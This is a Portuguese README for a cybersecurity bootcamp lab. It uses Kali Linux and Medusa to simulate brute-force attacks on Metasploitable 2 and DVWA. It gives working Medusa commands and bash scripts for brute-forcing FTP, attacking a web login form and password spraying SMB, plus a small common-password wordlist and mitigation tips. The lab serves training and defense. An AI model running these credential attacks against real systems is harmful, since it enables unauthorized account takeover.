# 🔐 Simulação de Ataques de Força Bruta com Kali Linux e Medusa

Projeto prático utilizando Kali Linux e a ferramenta Medusa, em conjunto com ambientes vulneráveis (por exemplo, Metasploitable 2 e DVWA), para simular cenários de ataque de força bruta e exercitar medidas de prevenção. 

Desenvolvido através do Bootcamp Cibersegurança 2025 - Santander através da plataforma DIO.

> **Aviso:** Este projeto é **apenas para fins educacionais**. Não execute em sistemas reais!

---

## 🎯 Objetivos do Projeto
- Configurar um ambiente seguro para testes de força bruta.
- Utilizar **Medusa** para ataques simulados em serviços vulneráveis.
- Documentar comandos, wordlists e recomendações de mitigação.

---

## 🖥️ Configuração do Ambiente
### ✅ Requisitos
- **VirtualBox** instalado.
- Duas VMs:
  - **Kali Linux** (atacante)
  - **Metasploitable 2** (alvo)
- Rede: **Host-Only** para comunicação interna.

### Passos:
1. Crie duas VMs no VirtualBox.
2. Configure a rede como **Host-Only**.
3. Inicie Kali e Metasploitable.
4. Teste conectividade:
```bash
ping <IP_Metasploitable>
```

---

## 🔍 Cenários de Ataque Simulado
### 1️⃣ Força Bruta em FTP
Comando:
```bash
medusa -h <IP_ALVO> -u usuario -P wordlist.txt -M ftp
```

### 2️⃣ Automação em Formulário Web (DVWA)
Comando:
```bash
medusa -h <IP_ALVO> -u admin -P wordlist.txt -M http -m FORM:/dvwa/login.php:username=^USER^:password=^PASS^:Login=Login
```

### 3️⃣ Password Spraying em SMB
Comando:
```bash
medusa -h <IP_ALVO> -U usuarios.txt -p senha123 -M smbnt
```

---

## 📂 Wordlists
Exemplo simples:
```
admin
root
user
123456
senha
```
Arquivo: `wordlist.txt`

---

## ⚙️ Scripts de Automação
### FTP:
```bash
#!/bin/bash
IP="192.168.56.101"
USER="usuario"
WORDLIST="wordlist.txt"
medusa -h $IP -u $USER -P $WORDLIST -M ftp
```

### DVWA:
```bash
#!/bin/bash
IP="192.168.56.101"
USER="admin"
WORDLIST="wordlist.txt"
medusa -h $IP -u $USER -P $WORDLIST -M http -m FORM:/dvwa/login.php:username=^USER^:password=^PASS^:Login=Login
```

### SMB:
```bash
#!/bin/bash
IP="192.168.56.101"
USERS="usuarios.txt"
PASSWORD="senha123"
medusa -h $IP -U $USERS -p $PASSWORD -M smbnt
```

---

## 🛡️ Recomendações de Mitigação
- **Política de senhas fortes**.
- **Bloqueio após tentativas falhas**.
- **Monitoramento de logs**.
- **Firewall e IDS**.
- **Autenticação multifator**.

---

## ▶️ Como Executar
1. Clone este repositório:
```bash
git clone https://github.com/seuusuario/medusa-simulacao.git
cd medusa-simulacao
```
2. Adicione suas wordlists e scripts.
3. Execute os testes conforme documentado.

> Este projeto é apenas para fins educacionais.
